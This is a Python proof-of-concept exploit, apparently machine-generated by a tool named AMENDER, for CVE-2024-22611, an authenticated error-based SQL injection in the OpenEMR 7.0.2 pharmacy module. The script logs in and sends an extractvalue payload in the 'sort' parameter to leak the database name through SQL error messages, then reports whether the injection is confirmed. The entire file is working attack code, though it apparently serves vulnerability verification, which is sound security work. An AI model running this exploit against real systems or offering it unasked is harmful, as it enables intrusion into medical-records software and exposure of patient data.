#!/usr/bin/env python3
"""
AMENDER synthesized PoC - CVE-2024-22611
========================================
OpenEMR 7.0.2 authenticated error-based SQL injection in the pharmacy module
(controller.php -> C_Pharmacy -> Pharmacy.class.php, "sort" parameter).

Implements ONLY the read/confirm path: authenticate, send the documented GET
request with the error-based payload in the "sort" parameter, print the
response body, and report whether the confirm pattern was found. It never
writes, deletes, modifies, or executes anything on the target.

Canonical AMENDER interface:
  --target     base URL of the OpenEMR instance (e.g. http://127.0.0.1:8080)
  --user       username (default: admin)
  --password   password (or AMENDER_PASSWORD env var)
  --site       site id (default: default)
  --probe-file SQL injection payload placed into the "sort" parameter
               (defaults to the documented error-based payload)

Exit codes:
  0  confirm_pattern found in the response (injection confirmed)
  2  request completed but confirm_pattern was NOT found
  3  environment / network / auth error
"""
import argparse
import os
import re
import sys

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.stderr.write("[PoC] ERROR: the requests library is required.\n")
    sys.exit(3)

CONFIRM_PATTERNS = ["XPATH syntax error", "Query Error", "query failed",
                    "You have an error in your SQL syntax"]
FAIL_MARKERS = ["login_screen.php?error=1", "login_screen.php", "authUser", "You need to login"]
VULN_ENDPOINT = "/controller.php"
AUTH_PATH = "/interface/main/main_screen.php"
LOGIN_PAGE = "/interface/login/login.php"
DEFAULT_PAYLOAD = (
    " AND extractvalue(5829,concat(0x7e,(SELECT "
    "CONCAT(0x7e,database(),0x7e))))"
)


def build_login_data(user, password):
    return dict(
        new_login_session_management="1",
        authProvider="Default",
        authUser=user,
        clearPass=password,
        languageChoice="1",
    )


def build_vuln_params(payload):
    # Flag-style params (pharmacy, list) are sent with empty values so that
    # OpenEMR controller.php dispatch sees them as present; the injection
    # rides in the "sort" parameter.
    return dict(
        pharmacy="",
        list="",
        process="true",
        sort=payload,
    )


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2024-22611 synthesized PoC (read/confirm only)")
    parser.add_argument("--target", default=os.environ.get("AMENDER_TARGET", "http://127.0.0.1:8080"), help="Base URL of the OpenEMR instance")
    parser.add_argument("--user", default="admin", help="Username")
    parser.add_argument("--password", default=None, help="Password (or AMENDER_PASSWORD env var)")
    parser.add_argument("--site", default="default", help="Site id")
    parser.add_argument("--probe-file", dest="probe_file", default=DEFAULT_PAYLOAD,
                        help="SQL injection payload for the sort parameter")
    args = parser.parse_args()

    password = args.password or os.environ.get("AMENDER_PASSWORD")
    if not password:
        sys.stderr.write("[PoC] ERROR: no password (use --password or AMENDER_PASSWORD).\n")
        sys.exit(3)

    base = args.target.rstrip("/")
    payload = args.probe_file
    # The canonical AMENDER harness passes --probe-file as a filesystem path
    # (e.g. /etc/passwd). This CVE is error-based SQL injection, so a file
    # path is not a valid payload and would be injected literally, breaking
    # the SQL syntax. If the probe value is an existing file or does not look
    # like a SQL fragment, fall back to the documented error-based payload.
    if os.path.exists(payload) or "SELECT" not in payload.upper():
        payload = DEFAULT_PAYLOAD

    sess = requests.Session()
    sess.headers["User-Agent"] = "AMENDER-PoC/CVE-2024-22611"

    login_url = base + AUTH_PATH + "?auth=login&site=" + args.site
    try:
        sess.post(
            login_url,
            data=build_login_data(args.user, password),
            timeout=30,
            verify=False,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        sys.stderr.write("[PoC] ERROR: login request failed: %s\n" % exc)
        sys.exit(3)

    vuln_url = base + VULN_ENDPOINT
    try:
        resp = sess.get(
            vuln_url,
            params=build_vuln_params(payload),
            timeout=30,
            verify=False,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        sys.stderr.write("[PoC] ERROR: vulnerability request failed: %s\n" % exc)
        sys.exit(3)

    body = resp.text
    print(body)

    if any(p in body for p in CONFIRM_PATTERNS):
        sys.stderr.write("[PoC] [+] CONFIRMED: error-based SQL injection pattern found in response.\n")
        sys.exit(0)

    for marker in FAIL_MARKERS:
        if marker in body:
            sys.stderr.write("[PoC] Auth/redirect marker present; exploit not confirmed.\n")
            break

    sys.stderr.write("[PoC] confirm pattern not found; exploit not confirmed.\n")
    sys.exit(2)


if __name__ == "__main__":
    main()
